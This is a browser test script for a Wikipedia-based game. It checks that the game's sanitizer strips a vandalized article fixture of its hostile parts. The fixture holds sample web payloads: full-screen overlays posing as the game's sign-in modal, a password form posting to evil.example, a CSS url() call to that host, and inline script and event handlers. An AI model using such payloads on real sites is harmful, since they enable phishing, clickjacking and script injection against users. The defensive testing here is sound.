#!/usr/bin/env node
// Article HTML is user-editable: a vandalized article must not cover or imitate
// the game's interface, and cleaning it must not break reading it. Runs offline
// (every Wikipedia request is answered here) against its own server.js.
//
// Usage: node scripts/testArticleHtml.js

const { startServer, engines, makeChecker } = require('./browserTestKit');

const DESTS = ['Alpha', 'Beta', 'Gamma'];
const FIXTURE = `<!DOCTYPE html><html><body>
<section>
<p>Lead with <a href="./Alpha">Alpha</a> and <a href="./Beta">Beta</a>.</p>
<div id="evilFixed" style="position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:99999;background:#c00">STYLE OVERLAY</div>
<div id="evilSticky" style="position:sticky;top:0;z-index:99999">sticky</div>
<div class="name-modal-bg"><div class="name-modal">CLASS OVERLAY sign in again</div></div>
<div class="modal-backdrop">second class overlay</div>
<div class="checkpoint-flash">flash</div>
<div style="position:absolute;top:-400px;left:0;width:100%;height:400px;background:#00c">ABSOLUTE OVERLAY</div>
<div style="margin-top:-900px;height:100px;background:url(https://evil.example/x.png)">pulled up</div>
<style>.wiki-content p { display:none } #game .game-header { display:none }</style>
<form action="https://evil.example/login" name="loginForm"><fieldset><legend>Log in</legend>
<label>Password <input type="password" name="pw"></label><textarea></textarea>
<select><optgroup><option>one</option></optgroup></select><button formaction="https://evil.example/">Send</button>
<output>out</output><datalist><option>x</option></datalist></fieldset></form>
<map name="m"><area shape="rect" coords="0,0,9,9" href="https://evil.example/"></map>
<div id="mpStartBtn">clash one</div><div id="startBtn">clash two</div><div id="wikiContainer">clash three</div>
<script>window.__pwned = 1;</script>
<img src="https://upload.wikimedia.org/broken.png" onerror="window.__pwned = 2" alt="x">
<p onclick="window.__pwned = 3" id="handler">has a handler</p>
</section>
<section>
<p>Visible<span style="display:none">SORTKEY</span><span style="visibility:hidden">INVISIBLE</span> text.</p>
<div style="display:none">HIDDEN SWITCHER <a href="./Gamma">Gamma</a></div>
<table style="display:none"><tbody><tr><td>HIDDEN TABLE <a href="./Delta">Delta</a></td></tr></tbody></table>
<p>Formula: <span class="mwe-math-element"><span class="mwe-math-mathml-a11y" style="display: none;"><math><mi>MATHCOPY</mi></math></span><img
 class="mwe-math-fallback-image-inline" src="https://wikimedia.org/api/rest_v1/media/math/render/svg/abc" aria-hidden="true"
 style="vertical-align: -0.671ex; width:24ex; height:6ex;" alt="E=mc^2"></span></p>
<table id="sized" class="wikitable" style="width:300px;background-color:#202020"><tbody><tr><td style="color:white;text-align:center">white on dark</td></tr></tbody></table>
<div style="position:relative;width:200px;height:100px" id="map"><div style="position:absolute;left:50%;top:20px">pin</div></div>
<p><span style="color:var(--color-base,#ff0000);font-size:200%">fallback colour</span></p>
</section>
<section><h2 id="First_part">First part</h2>
<p><a href="./Test_article#Deep_anchor">to anchor</a> <a href="./Test_article#Second_part">to second</a> <a href="./Test_article#results">to results</a></p>
${'<p>filler</p>'.repeat(60)}</section>
<section><h2 id="Second_part">Second part</h2>${'<p>filler</p>'.repeat(40)}
<p><span id="Deep_anchor">deep anchor</span></p><div id="results">anchor named results</div>${'<p>filler</p>'.repeat(60)}</section>
</body></html>`;

const MATH_SVG = '<svg xmlns="http://www.w3.org/2000/svg" width="240" height="60" viewBox="0 0 240 60"><rect width="240" height="60"/></svg>';

async function run(ctx, port, check) {
  await ctx.route('**/*', (route) => {
    const url = new URL(route.request().url());
    if (url.host === `localhost:${port}`) return route.continue();
    if (url.pathname.startsWith('/api/rest_v1/page/html/')) {
      return route.fulfill({ body: FIXTURE, contentType: 'text/html', headers: { 'access-control-allow-origin': '*' } });
    }
    if (url.pathname.includes('/math/render/')) return route.fulfill({ body: MATH_SVG, contentType: 'image/svg+xml' });
    return route.abort();
  });
  const page = await ctx.newPage();
  const errors = [];
  page.on('pageerror', (e) => errors.push(e.message));
  await page.goto(`http://localhost:${port}/`, { waitUntil: 'domcontentloaded' });
  await page.evaluate(async () => {
    showScreen('game');
    currentArticle = 'Test_article';
    myPath = ['Test_article'];
    await loadArticle('Test_article');
  });
  await page.waitForFunction(() => [...document.querySelectorAll('#wikiContent img')].every(i => i.complete));

  check('sanitizer is DOMPurify 3.5.2', await page.evaluate(() => DOMPurify.version === '3.5.2'));

  const r = await page.evaluate(() => {
    const c = document.getElementById('wikiContent');
    const all = [...c.querySelectorAll('*')];
    const styles = all.map(e => getComputedStyle(e));
    // What is on top at a grid of points outside the article box?
    const box = document.getElementById('wikiContainer').getBoundingClientRect();
    let covered = 0;
    for (let x = 5; x < innerWidth; x += 40) {
      for (let y = 5; y < box.top - 2; y += 12) {
        const hit = document.elementFromPoint(x, y);
        if (hit && c.contains(hit)) covered++;
      }
    }
    const surrender = document.querySelector('.surrender-btn');
    const s = surrender.getBoundingClientRect();
    const img = c.querySelector('img.mwe-math-fallback-image-inline');
    const table = c.querySelector('table.wikitable');
    const pin = [...all].find(e => e.textContent === 'pin' && !e.children.length);
    const fallback = all.find(e => e.textContent === 'fallback colour' && e.tagName === 'SPAN');
    return {
      classPositions: ['.name-modal-bg', '.modal-backdrop', '.checkpoint-flash'].map(q => getComputedStyle(c.querySelector(q)).position),
      covered,
      surrenderOnTop: document.elementFromPoint(s.x + s.width / 2, s.y + s.height / 2) === surrender,
      headerShown: getComputedStyle(document.querySelector('#game .game-header')).display !== 'none',
      fixed: styles.filter((st, i) => all[i].getAttribute('style') && /fixed|sticky/.test(st.position)).length,
      zIndex: all.filter(e => e.style.zIndex).length,
      urls: all.filter(e => /url\(/.test(e.getAttribute('style') || '')).length,
      pulledUp: all.filter(e => parseFloat(e.style.marginTop) < -40).length,
      forms: c.querySelectorAll('form,input,button,textarea,select,option,optgroup,fieldset,label,legend,output,datalist,area,map,style,script').length,
      badAttrs: all.filter(e => [...e.attributes].some(a => /^(on|form|id$|name$|action$)/.test(a.name))).length,
      pwned: window.__pwned,
      appIds: ['mpStartBtn', 'results', 'wikiContainer'].filter(id => c.contains(document.getElementById(id))),
      text: c.innerText,
      links: [...c.querySelectorAll('a[data-article]')].map(a => a.getAttribute('data-article')),
      img: img && { w: img.getBoundingClientRect().width, h: img.getBoundingClientRect().height, va: img.style.verticalAlign },
      tableWidth: table.style.width,
      cell: [getComputedStyle(table).backgroundColor, getComputedStyle(table.querySelector('td')).color],
      pin: pin && [getComputedStyle(pin).position, pin.style.left],
      fallback: fallback && getComputedStyle(fallback).color,
    };
  });

  check('article covers nothing above the article box', r.covered === 0, r.covered);
  check('Surrender stays on top', r.surrenderOnTop);
  check('our classes do not float article content over the article', r.classPositions.every(x => x === 'static'), r.classPositions);
  check('article <style> does not restyle the game', r.headerShown && r.text.includes('Lead with'));
  check('no fixed or sticky position from inline style', r.fixed === 0, r.fixed);
  check('no z-index, url() or large negative margin', r.zIndex + r.urls + r.pulledUp === 0, [r.zIndex, r.urls, r.pulledUp]);
  check('no form elements, image maps, style or script', r.forms === 0, r.forms);
  check('no id, name, form or handler attributes', r.badAttrs === 0, r.badAttrs);
  check('no article script ran', r.pwned === undefined, r.pwned);
  check('game ids still point at the game', r.appIds.length === 0, r.appIds);
  check('hidden text stays hidden', !/SORTKEY|INVISIBLE|HIDDEN|MATHCOPY/.test(r.text), r.text.match(/SORTKEY|INVISIBLE|HIDDEN|MATHCOPY/g));
  check('article links unchanged, hidden ones included', JSON.stringify(r.links) === JSON.stringify([...DESTS, 'Delta']), r.links);
  check('formula keeps its size', r.img && r.img.w > 100 && r.img.w < 260 && Math.abs(r.img.w / r.img.h - 4) < 0.1, r.img);
  check('formula keeps its baseline', r.img && r.img.va === '-0.671ex', r.img);
  check('table width and light-on-dark colours kept', r.tableWidth === '300px' && r.cell[0] === 'rgb(32, 32, 32)' && r.cell[1] === 'rgb(255, 255, 255)', r.cell);
  check('map label stays placed', r.pin && r.pin[0] === 'absolute' && r.pin[1] === '50%', r.pin);
  check('var() fallback colour applied', r.fallback === 'rgb(255, 0, 0)', r.fallback);

  // Contents list and "§" links: each must bring its own target to the top.
  const jump = (selector, index) => page.evaluate(async ([sel, i]) => {
    const box = document.getElementById('wikiContainer');
    box.scrollTop = 0;
    const real = Element.prototype.scrollIntoView;
    let hit = null;
    Element.prototype.scrollIntoView = function () { hit = this; real.call(this, { block: 'start' }); };
    document.querySelectorAll('#wikiContent ' + sel)[i].click();
    Element.prototype.scrollIntoView = real;
    return hit && { inArticle: document.getElementById('wikiContent').contains(hit), text: hit.textContent.trim(), scrolled: box.scrollTop > 0 };
  }, [selector, index]);
  for (const [name, selector, index, want] of [
    ['contents: first heading', '.wiki-toc-item', 0, 'First part'],
    ['contents: second heading', '.wiki-toc-item', 1, 'Second part'],
    ['§ link to a non-heading anchor', 'a[data-scroll]', 0, 'deep anchor'],
    ['§ link to a heading', 'a[data-scroll]', 1, 'Second part'],
    ['§ link to an id the game also uses', 'a[data-scroll]', 2, 'anchor named results'],
  ]) {
    const got = await jump(selector, index);
    check(name, got && got.inArticle && got.text === want && got.scrolled, got);
  }
  check('no page errors', errors.length === 0, errors);
}

(async () => {
  const server = await startServer();
  const { check, report } = makeChecker();
  try {
    for (const { name, browser, options } of await engines()) {
      console.log(`\n${name}`);
      const ctx = await browser.newContext(options);
      try { await run(ctx, server.port, check); }
      catch (e) { check('run completed', false, e.message.split('\n')[0]); }
      await ctx.close();
    }
  } finally {
    await engines.close();
    server.stop();
  }
  report();
})().catch((e) => { console.error(e); process.exit(1); });
